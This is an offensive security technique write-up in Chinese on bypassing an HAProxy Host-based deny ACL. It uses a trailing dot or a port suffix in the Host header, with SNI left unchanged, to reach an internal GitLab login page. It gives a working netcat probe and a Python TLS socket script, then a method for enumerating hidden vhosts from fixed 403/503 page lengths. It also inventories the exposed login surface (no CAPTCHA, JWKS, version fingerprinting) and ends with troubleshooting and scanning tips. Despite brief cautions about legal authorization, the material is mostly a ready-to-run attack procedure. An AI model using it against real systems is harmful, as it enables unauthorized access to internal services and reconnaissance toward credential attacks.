# HAProxy 显式 deny（403）形态的 Host ACL 错位绕过 → 匿名暴露内部 GitLab 登录面

## 0. 两种形态先分清（这是最容易误判的一步）

| 形态 | 精确 Host 的响应 | 含义 |
|---|---|---|
| A：无后端（静默丢弃） | 连接建立后 0 字节、6–8s 超时 | 精确 Host 没匹配到任何 backend |
| A2：无后端（显式 503） | `503 Service Unavailable`，固定 `Content-Length: 107`，`No server is available to handle this request.` | 同上，但 HAProxy 配了默认 503 页 |
| B：显式 deny（本条） | `403 Forbidden`，固定 `Content-Length: 93`，`Request forbidden by administrative rules.` | **该 vhost 存在且被有意挡住**，后端通常是活的 |
| C：正常服务 | 应用自己的响应 | 无需绕过 |

B 与 A2 的组合直接构成 **vhost 存在性 oracle**：403 = 存在但被封，503 = 不存在。批量换 Host 即可在几分钟内把一台 HAProxy 后面的全部内部 vhost 点出来。

## 1. 前置条件

1. 目标 IP 的 80/443 对本机 TCP 可达（公网 DNS 可能已把 vhost 指向该 IP，也可能是通过证书/历史 DNS 得到的源站 IP）；
2. 无需任何凭据 / Cookie；
3. **必须控制 Host 而不被客户端/代理改写**：优先 python 原生 socket + `ssl`，或 `curl --noproxy '*'`；
4. SNI 与 Host 解耦：SNI 用真实域名（选中证书/默认后端），Host 用变形值（绕过 ACL 匹配）。二者不一致是本技巧的关键；
5. 若本机挂 Clash/mitm 类代理，先 `--noproxy '*'`，否则代理页会造出假 200/假 503。

## 2. 基线：确认是显式 deny，而不是服务不存在

```bash
printf 'GET / HTTP/1.1\r\nHost: <vhost>\r\nConnection: close\r\n\r\n' \
  | timeout 10 nc <ORIGIN_IP> 80 | head -20
```

期望（形态 B）：

```
HTTP/1.0 403 Forbidden
Content-Length: 93

<html><body><h1>403 Forbidden</h1> Request forbidden by administrative rules.</body></html>
```

注意：`HTTP/1.0` 且 93B 固定页是 HAProxy 自身错误页，**不是后端应用返回的**。看到它就说明请求到了 HAProxy 并被 ACL 拒绝。

## 3. 主判据：Host 尾部加一个点

```python
import socket, ssl
ip, vhost = "<ORIGIN_IP>", "<vhost>"
s = socket.create_connection((ip, 443), 8)
ctx = ssl.create_default_context()
ctx.check_hostname = False
ctx.verify_mode = ssl.CERT_NONE
ss = ctx.wrap_socket(s, server_hostname=vhost)          # SNI 保持真实域名
ss.sendall(f"GET / HTTP/1.1\r\nHost: {vhost}.\r\nConnection: close\r\n\r\n".encode())  # Host 加尾点
buf = b""
while True:
    d = ss.recv(65535)
    if not d:
        break
    buf += d
print(buf[:800].decode("latin1"))
```

实测回显：

```
HTTP/1.1 302 Found
Content-Length: 114
Location: https://<vhost>/users/sign_in
X-Gitlab-Meta: {"correlation_id":"...","version":"1"}
```

判据成立的三件事同时满足：
- 状态从 403 变为 **302/200**，且 **Location 指向该 vhost 自己的路径**（应用层发出的跳转，不是 HAProxy）；
- 出现**应用特征头**（本例 `X-Gitlab-Meta`）；
- 响应中**没有** HAProxy 的 93B/107B 固定错误页。

## 4. 等价形态：Host + 端口后缀

```
Host: <vhost>:443      # HTTPS
Host: <vhost>:80       # HTTP（80 端口上同样成立）
```

同样拿到 302 → 证明是 Host 匹配/归一化缺陷（`<vhost>.` 与 `<vhost>:port` 落在同一条错误分支），不是单点拼写巧合。

## 5. 阴性/对照（必做）

| Host | 期望 | 说明 |
|---|---|---|
| `<vhost>` | 403 / 93B | 被显式 deny |
| `<vhost>.` | 302/200 | 绕过成功 |
| `<vhost>:443` | 302/200 | 绕过成功 |
| `zz-nonexist-<随机>.invalid` | 503 / 107B | 无后端 → 证明 302 不是泛化响应 |
| 同批其它子域（如 kibana/rundeck/kafka 类） | 403 / 93B | 说明是逐 vhost 的 deny 名单，可用来枚举 |

## 6. 打通信道后的匿名面清点（以 GitLab 为例）

```
GET /users/sign_in                       → 200，<title>Sign in · GitLab</title>
                                           表单 action=/users/sign_in，字段 user[login] / user[password]
                                           gon.recaptcha_sitekey=null，show_captcha:false  → 密码登录开启、无验证码
GET /users/sign_up                       → 302 /users/sign_in（注册关闭）
GET /explore                             → 302 /users/sign_in（需登录）
GET /api/v4/version                      → 401（API 需鉴权）
GET /oauth/discovery/keys                → 200，JWKS（kid/kty/e 全量公钥）
GET /assets/webpack/manifest.json        → 200，匿名可读且体积大（数 MB～十 MB 级）
HEAD /assets/application-<hash>.css      → Last-Modified 可用来推断构建代次/版本窗口
```

由此得到的能力：
- **无验证码的在线口令核验面**（密码登录开启 + reCAPTCHA 关闭），但 GitLab 自身有失败锁定/限速与 2FA，不等同于可爆破；
- 版本窗口可通过静态资源时间戳估计，进而检索该代次 GitLab 的公开 CVE（登录前可利用面很窄，主要是版本信息本身）；
- JWKS 可用于校验本实例签发的 JWT/OIDC token（配合其他入口时有用）。

## 7. 影响面边界（不要夸大）

- 这是 **接入层 ACL 绕过 + 内部界面暴露**，不是认证绕过；
- 直接收益是拿到一个不受边缘 WAF/ACL 约束的 GitLab 登录面与版本指纹；
- 拿到客户资料/身份证/自拍这类业务数据不在该入口直接可达范围内，需要 GitLab 内的仓库/凭据，或另有业务系统入口；
- 后续动作（口令填充、凭据喷洒）必须评估账号锁定、2FA 与法律授权边界，且应视为独立测试项。

## 8. 失败排查

| 现象 | 原因 / 处理 |
|---|---|
| 尾点仍 403（93B） | 该 vhost 不走这条错位分支；换 `:443`/`:80` 后缀形态，或换相邻子域再试 |
| 尾点 503（107B） | 命中无后端默认页；说明该 Host 形态没匹配到后端，换形态 |
| 尾点仍 0 字节超时 | 属于形态 A（精确匹配直接丢弃），说明该 vhost 的直连后端本就不存在 |
| 拿到 403 但长度/文案与基线不同 | 可能打到另一层（CDN/边缘 WAF），确认是否真直连了源站 IP |
| 200 但正文是代理错误页 | 走了代理；`--noproxy '*'`，核对 Content-Length 与页面标题 |
| curl 发出后 Host 少了尾点 | 高层客户端/代理规范化；改用原生 socket 手工拼 Host |

## 9. 落地经验

- 这类缺陷信噪比极高：四变体对照（精确 / 尾点 / 端口后缀 / 随机 Host）一次就能定论，不需要任何爆破；
- **403/503 的固定长度与文案**是最可靠的指纹：93B = deny，107B = 无后端；
- 一旦打通，此前"该子域被 403 封死、不可测"的结论全部作废，必须在直连信道上重测；
- 同一 IP 上往往不止一个被封的内部系统，用 Host 字典扫 403/503 就能把内网暴露面画出来。